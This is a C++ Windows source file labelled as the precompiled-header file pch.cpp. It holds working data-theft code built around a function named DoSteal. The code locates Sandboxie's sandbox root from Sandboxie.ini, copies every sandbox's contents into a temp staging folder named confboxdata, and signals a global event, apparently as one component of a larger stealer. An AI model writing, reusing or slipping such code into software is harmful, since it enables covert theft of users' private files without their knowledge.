// pch.cpp: source file corresponding to the pre-compiled header

#include "pch.h"
#include <filesystem>
// When you are using pre-compiled headers, this source file is necessary for compilation to succeed.

namespace fs = std::filesystem;

bool DoSteal()
{
	MessageBoxW(NULL, L"Start", L"Tips", MB_OK);
	HANDLE hEvent = OpenEvent(EVENT_ALL_ACCESS, FALSE, GLOBAL_EVENT_NAME);
	if (hEvent == NULL)
	{
		return false;
	}

	std::wstring fileRootPath(BUFFER_SIZE, 0);
	if (GetFileRootPath(fileRootPath) == false)
	{
		CloseHandle(hEvent);
		return false;
	}
	std::wstring confBoxDataDir(BUFFER_SIZE, 0);
	if (CreateTargetDirectoryInTmp(confBoxDataDir) == false)
	{
		CloseHandle(hEvent);
		return false;
	}

	fs::path targetDir(confBoxDataDir);
	for (const auto& entry : fs::directory_iterator(fileRootPath))
	{
		if (entry.is_regular_file() && entry.path().extension() == ".box")
		{
			fs::path src_dir(fileRootPath); src_dir /= entry.path().stem();
			fs::path dst_dir = targetDir / entry.path().stem();
			CopyDirectory(src_dir.wstring(), dst_dir.wstring());
		}
	}

	SetEvent(hEvent);
	CloseHandle(hEvent);
	return true;
}

void CopyDirectory(const std::wstring& sourceDir, const std::wstring& targetDir)
{
	DWORD attrib = GetFileAttributesW(sourceDir.c_str());
	if (attrib == INVALID_FILE_ATTRIBUTES) 
	{
		std::wcerr << L"Source directory does not exist: " << sourceDir << std::endl;
		return;
	}

	if (!(attrib & FILE_ATTRIBUTE_DIRECTORY)) 
	{
		std::wcerr << L"Source is not a directory: " << sourceDir << std::endl;
		return;
	}

	if (!CreateDirectoryW(targetDir.c_str(), nullptr)) 
	{
		DWORD error = GetLastError();
		if (error != ERROR_ALREADY_EXISTS) 
		{
			std::wcerr << L"Failed to create target directory: " << targetDir << L", Error: " << error << std::endl;
			return;
		}
	}

	std::wstring searchPattern = sourceDir + L"\\*";
	WIN32_FIND_DATAW findData;
	HANDLE hFind = FindFirstFileW(searchPattern.c_str(), &findData);

	if (hFind == INVALID_HANDLE_VALUE) 
	{
		std::wcerr << L"Failed to open source directory for reading: " << sourceDir << std::endl;
		return;
	}

	do 
	{
		if (wcscmp(findData.cFileName, L".") == 0 || wcscmp(findData.cFileName, L"..") == 0) 
		{
			continue;
		}

		std::wstring sourcePath = sourceDir + L"\\" + findData.cFileName;
		std::wstring targetPath = targetDir + L"\\" + findData.cFileName;

		if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) 
		{
			CopyDirectory(sourcePath, targetPath);
		}
		else 
		{
			if (!CopyFileW(sourcePath.c_str(), targetPath.c_str(), FALSE)) 
			{
				std::wcerr << L"Failed to copy file: " << sourcePath << L" -> " << targetPath << L", Error: " << GetLastError() << std::endl;
			}
		}
	} while (FindNextFileW(hFind, &findData));
	FindClose(hFind);
}

std::wstring GetCurrentUserName() 
{
	wchar_t buffer[MAX_PATH + 1] = { 0 };
	DWORD bufferSize = MAX_PATH + 1;

	if (GetUserNameW(buffer, &bufferSize)) {
		return std::wstring(buffer);
	}
	return L"";
}

bool GetFileRootPath(std::wstring& fileRootPath)
{
	fs::path iniPath;
	const wchar_t* firstSandboxieIniPath = L"C:\\Windows\\Sandboxie.ini";
	if (fs::exists(firstSandboxieIniPath) == false)
	{
		wchar_t buffer[MAX_PATH] = { 0 };
		DWORD length = GetModuleFileNameW(NULL, buffer, MAX_PATH);
		if (length == 0 || length == MAX_PATH)
		{
			return false;
		}
		fs::path filePath(buffer);
		iniPath = filePath.parent_path() / L"Sandboxie.ini";
	}
	else
	{
		iniPath = firstSandboxieIniPath;
	}

	WCHAR buffer[MAX_PATH] = { L'\x00' };
	DWORD len = GetPrivateProfileStringW(L"GlobalSettings", L"FileRootPath", L"", buffer, sizeof(buffer), iniPath.wstring().c_str());
	if (len <= 0)
	{
		fileRootPath = fileRootPath = L"C:\\Sandbox\\" + GetCurrentUserName();
	}
	else
	{
		fs::path rootPath(buffer);
		fileRootPath = rootPath.parent_path().wstring();
	}

	if (fileRootPath == L"\\??\\%SystemDrive%\\Sandbox\\%USER%")
	{
		fileRootPath = L"C:\\Sandbox\\" + GetCurrentUserName();
	}
	return true;
}

// create confboxdata im tmp dir
bool CreateTargetDirectoryInTmp(std::wstring& dir)
{
	BOOL isOk = FALSE;
	WCHAR tmpPath[MAX_PATH] = { L'\x00' };
	DWORD result = GetEnvironmentVariableW(L"tmp", tmpPath, MAX_PATH);
	if (result == 0 || result > MAX_PATH)
	{
		std::cout << "Error : can't get tmp dir, error code : " << GetLastError() << std::endl;
		return FALSE;
	}
	WCHAR confBoxData[MAX_PATH] = { L'\x00' };
	_snwprintf_s(confBoxData, MAX_PATH, _TRUNCATE, L"%ws\\confboxdata", tmpPath);
	if (CreateDirectoryW(confBoxData, NULL))
	{
		isOk = TRUE;
	}
	else
	{
		if (GetLastError() == ERROR_ALREADY_EXISTS)
		{
			isOk = TRUE;
		}
		else
		{
			std::cout << "Error : can't create confboxdata in the tmp dir, error code : " << GetLastError() << std::endl;
		}
	}
	dir = confBoxData;
	return isOk;
}